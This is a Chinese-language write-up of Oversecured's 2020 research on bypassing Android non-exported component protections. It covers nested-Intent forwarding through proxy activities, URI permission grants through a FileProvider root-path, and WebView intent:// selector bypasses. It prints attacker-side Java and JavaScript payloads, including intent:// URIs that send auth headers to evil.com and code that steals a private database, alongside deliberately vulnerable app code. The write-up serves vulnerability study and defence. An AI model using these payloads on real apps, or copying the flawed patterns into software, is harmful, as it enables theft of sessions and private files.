# [事件] Android代理Activity转发嵌套Intent突破未导出边界（Oversecured）

* **攻击类型**：Android 组件权限边界绕过（Access to App Protected Components） · 导出代理组件嵌套 Intent 转发、`GrantUriPermissions` 越权授信与 WebView `intent://` URI 解析劫持
* **活跃时间与地区**：2020 年 8 月 5 日公开披露（Oversecured 技术研究报告） · 全球范围 Android 应用生态 · **定量指标**：据 Oversecured 统计，超过 **80%** 的受测 Android 应用存在此类保护组件访问漏洞
* **涉事软件与样本**：
  * **典型受影响组件模型**：宿主应用 `com.victim` 中的导出代理组件 `.ProxyActivity`（`android:exported="true"`）、未导出敏感组件 `.AuthWebViewActivity`（`android:exported="false"`）、未导出 `ContentProvider`（`com.victim.ContentProvider`，`android:grantUriPermissions="true"`）及 `androidx.core.content.FileProvider`（`com.victim.files_provider`，配置文件 `res/xml/provider_paths.xml` 含 `<root-path>`）
  * **恶意构造端模型**：低权限第三方恶意应用 `com.attacker`（通过导出 `.LeakActivity` 接收被转发授权的 `content://` URI）或远程控制页（通过 `intent://` scheme 重定向触发 `WebViewClient.shouldOverrideUrlLoading()`）
  * **关键系统 API 与标识**：`getParcelableExtra("extra_intent")`、`startActivity()`、`sendBroadcast()`、`Intent.parseUri()`、`Intent.URI_INTENT_SCHEME`、`Intent.URI_ALLOW_UNSAFE`、`setSelector()`、`FLAG_GRANT_PERSISTABLE_URI_PERMISSION`、`FLAG_GRANT_PREFIX_URI_PERMISSION`、`FLAG_GRANT_READ_URI_PERMISSION`、`FLAG_GRANT_WRITE_URI_PERMISSION`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：探测宿主导出代理入口与未导出特权组件

* **行为序列与强迫交互**：
  1. 攻击者分析目标宿主应用 `com.victim` 的 `AndroidManifest.xml`，发现其同时包含导出代理组件（如 `android:exported="true"` 的 `.ProxyActivity`，或支持处理外部链接/DeepLink 的 WebView 组件）以及禁止外部直接调用的私有敏感组件（如 `android:exported="false"` 的 `.AuthWebViewActivity`、私密图片库 `com.victim.ContentProvider` 或配置的 `FileProvider`）。
  2. 若恶意应用直接向 `.AuthWebViewActivity` 发起 `startActivity()` 调用（携带 `"url": "http://evil.com/"`），Android 系统将直接抛出 `java.lang.SecurityException`（`Permission Denial: AuthWebViewActivity not exported from uid 1337`）予以阻断。
  3. 攻击者转而审计 `.ProxyActivity` 或 WebView 的 `shouldOverrideUrlLoading()` 实现，确认其从外部传入的 `Intent` 或 URL 中直接提取嵌套目标并转发启动，且未对目标组件及敏感标志位实施校验。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（该报告为针对 Android 受保护组件访问控制绕过机制的漏洞原理与利用分析）。

#### 阶段 2：构造嵌套 Intent、Selector 或 `intent://` 重定向载荷

* **行为序列与强迫交互**：
  1. **路径 A（本地应用通过 `Parcelable` 嵌套 Intent 投递）**：低权限恶意应用在 `MainActivity.java` 中构造内部 `extra` Intent：
     * 针对内部认证页面：将目标设为 `com.victim.AuthWebViewActivity`，附加 `"url": "http://evil.com/"`；随后将其作为 `"extra_intent"` 写入指向 `com.victim.ProxyActivity` 的外层 `Intent` 中。
     * 针对内部 `ContentProvider` / `FileProvider`：将 `extra` 的目标设为攻击者自身导出的 `com.attacker.LeakActivity`，设置 `FLAG_GRANT_PERSISTABLE_URI_PERMISSION | FLAG_GRANT_PREFIX_URI_PERMISSION | FLAG_GRANT_READ_URI_PERMISSION | FLAG_GRANT_WRITE_URI_PERMISSION` 标志，并将 `Data` 设为 `content://com.victim.provider/`（利用前缀授权一次覆盖全部条目）或 `content://com.victim.files_provider/root/data/data/com.victim/databases/secret.db`。
  2. **路径 B（WebView `intent://` 远程与选择器绕过）**：当目标应用可在内置 WebView 打开外部链接（通过导出 Activity、DeepLink、服务端 XSS 或客户端 MitM）时，攻击页面执行 `location.href = 'intent:#Intent;component=com.victim/.AuthWebViewActivity;S.url=http%3A%2F%2Fevil.com%2F;end'`。
  3. **绕过不完整过滤（Selector 与隐式匹配）**：即便开发者调用 `intent.setComponent(null)` 并追加 `android.intent.category.BROWSABLE` 过滤显式组件，攻击者仍可通过 `intent.setSelector()` 构造带 `SEL;component=com.victim/.AuthWebViewActivity` 的 URI 绕过；即便同时清空 `setSelector(null)`，若某个未导出 Activity 声明了 `<intent-filter>`（如 `scheme="victim"`、`host="secure_handler"`），攻击者仍可构造对应的隐式 `intent://` 触发该私有组件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：借宿主进程上下文转发启动私有组件并越权传递 URI 权限

* **行为序列与强迫交互**：
  1. 当恶意应用调用 `startActivity(intent)` 拉起 `com.victim.ProxyActivity` 时，代理组件直接执行 `startActivity((Intent) getIntent().getParcelableExtra("extra_intent"))`。
  2. 由于此次 `startActivity` 由 `com.victim` 自身进程发起，而应用在 Android 权限模型下对自身所有组件天然拥有完全访问权，系统不再拦截原本未导出的 `AuthWebViewActivity`，从而彻底击穿 `android:exported="false"` 的访问隔离。
  3. 在 `ContentProvider` / `FileProvider` 场景下，宿主进程执行嵌套 `Intent` 启动 `com.attacker.LeakActivity` 时，系统会依据宿主身份同步兑现嵌套 Intent 上的 `FLAG_GRANT_*_URI_PERMISSION` 授权，将原本仅宿主可访问的私有 Provider URI 读写权限直接授予低权限恶意应用（注：在 WebView `Intent.parseUri()` 路径中，标准 `URI_INTENT_SCHEME` 会自动忽略嵌入式 `Parcelable`/`Serializable` 对象及 `FLAG_GRANT_READ/WRITE_URI_PERMISSION` 标志，仅当开发者罕见地额外传入 `Intent.URI_ALLOW_UNSAFE` 时才会保留这些危险授权标志）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：会话凭据窃取、私有数据库/图片外传与任意代码执行提权

* **行为序列与强迫交互**：
  1. **用户会话凭据泄露**：被强制拉起的 `.AuthWebViewActivity` 读取恶意传入的 `"url"` 参数并携带 `getAuthHeaders()` 请求攻击者控制的 `http://evil.com/`，直接将用户认证会话与身份凭据发送至外部服务器。
  2. **私密照片与任意私有文件窃取**：`com.attacker.LeakActivity` 收到授权跳转后，调用 `getContentResolver().openInputStream()` 拼接访问 `content://com.victim.provider/image/1`、`image/2` 等批量窃取用户图片；若宿主 `FileProvider` 的 `provider_paths.xml` 配置了 `<root-path name="root" path="" />`，恶意应用可直接读取 `/data/data/com.victim/databases/secret.db` 并回传远程服务器。
  3. **应用内内容伪造与代码执行**：当攻击者借 `FLAG_GRANT_WRITE_URI_PERMISSION` 获得关键本地文件写入能力时，可进一步篡改应用内展示内容，甚至在可覆盖替换原生库（native library）的场景下实现任意代码执行（arbitrary code execution）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **存在漏洞的清单声明与代理转发代码**：
```xml
<!-- AndroidManifest.xml -->
<activity android:name=".ProxyActivity" android:exported="true" />
<activity android:name=".AuthWebViewActivity" android:exported="false" />
```
```java
// ProxyActivity：无校验转发嵌套 Intent
startActivity((Intent) getIntent().getParcelableExtra("extra_intent"));

// AuthWebViewActivity：向外部传入 URL 附加认证请求头
webView.loadUrl(getIntent().getStringExtra("url"), getAuthHeaders());
```

* **利用嵌套 Intent 访问未导出 `ContentProvider` / `FileProvider` 并窃取私有数据库**：
```xml
<!-- AndroidManifest.xml 中未导出但允许 URI 授权的 FileProvider 与攻击者接收页 -->
<provider
    android:name="androidx.core.content.FileProvider"
    android:exported="false"
    android:authorities="com.victim.files_provider"
    android:grantUriPermissions="true">
    <meta-data
        android:name="android.support.FILE_PROVIDER_PATHS"
        android:resource="@xml/provider_paths" />
</provider>

<activity android:name=".LeakActivity" android:exported="true" />
```
```xml
<!-- res/xml/provider_paths.xml：root-path 暴露根目录访问 -->
<?xml version="1.0" encoding="utf-8"?>
<paths>
    <root-path name="root" path="" />
    <files-path name="internal_files" path="." />
    <cache-path name="cache" path="" />
    <external-path name="external_files" path="images" />
</paths>
```
```java
// MainActivity.java（攻击端）：请求对任意私有文件或 Provider 前缀的持久化读写权限
Intent extra = new Intent();
extra.setFlags(Intent.FLAG_GRANT_PERSISTABLE_URI_PERMISSION
        | Intent.FLAG_GRANT_PREFIX_URI_PERMISSION
        | Intent.FLAG_GRANT_READ_URI_PERMISSION
        | Intent.FLAG_GRANT_WRITE_URI_PERMISSION);
extra.setClassName(getPackageName(), "com.attacker.LeakActivity");
extra.setData(Uri.parse("content://com.victim.files_provider/root/data/data/com.victim/databases/secret.db"));

Intent intent = new Intent();
intent.setClassName("com.victim", "com.victim.ProxyActivity");
intent.putExtra("extra_intent", extra);
startActivity(intent);
```
```java
// LeakActivity.java（攻击端）：通过 ContentResolver 直接读取目标文件流
InputStream i = getContentResolver().openInputStream(getIntent().getData());
// 可将文件流发送至远程服务器
```

* **WebView `intent://` URI 解析与 `setSelector` 绕过对抗**：
```java
// 存在缺陷的 WebViewClient 回调
public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
    Uri uri = request.getUrl();
    if ("intent".equals(uri.getScheme())) {
        startActivity(Intent.parseUri(uri.toString(), Intent.URI_INTENT_SCHEME));
        return true;
    }
    return super.shouldOverrideUrlLoading(view, request);
}
```
```javascript
// 网页侧触发未导出组件重定向
location.href = 'intent:#Intent;component=com.victim/.AuthWebViewActivity;S.url=http%3A%2F%2Fevil.com%2F;end';
```
```java
// 仅清空 component 仍可被 selector 绕过：
// "intent:#Intent;S.url=http%3A%2F%2Fevil.com%2F;SEL;component=com.victim/.AuthWebViewActivity;end"
Intent intent = new Intent();
intent.setSelector(new Intent().setClassName("com.victim", "com.victim.AuthWebViewActivity"));
intent.putExtra("url", "http://evil.com/");

// 完整过滤需同时置空 component 与 selector（但仍需防范非导出组件的隐式 intent-filter 匹配）
intent.addCategory("android.intent.category.BROWSABLE");
intent.setComponent(null);
intent.setSelector(null);
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Oversecured (2020-08-05) — Android: Access to App Protected Components](https://oversecured.com/blog/android-access-to-app-protected-components)
